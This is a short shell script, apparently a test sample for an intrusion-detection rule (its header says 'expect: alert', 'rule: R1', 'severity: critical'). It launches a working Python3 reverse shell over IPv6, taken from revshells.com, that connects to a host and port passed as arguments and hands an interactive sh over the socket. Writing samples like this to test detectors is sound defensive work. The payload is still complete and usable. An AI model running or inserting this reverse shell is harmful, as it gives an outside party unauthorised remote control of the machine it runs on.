#!/bin/sh
# @file python-ipv6.sh
# @brief The python shell over IPv6.
# @author Santiago Caicedo
#
# source: revshells.com, Python3 #2, with an IPv6 socket
# mode: reverse-tcp6
# needs: python3
# expect: alert
# rule: R1
# severity: critical

exec python3 -c 'import socket,subprocess,sys;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect((sys.argv[1],int(sys.argv[2])));subprocess.call(["sh","-i"],stdin=s.fileno(),stdout=s.fileno(),stderr=s.fileno())' "$1" "$2"
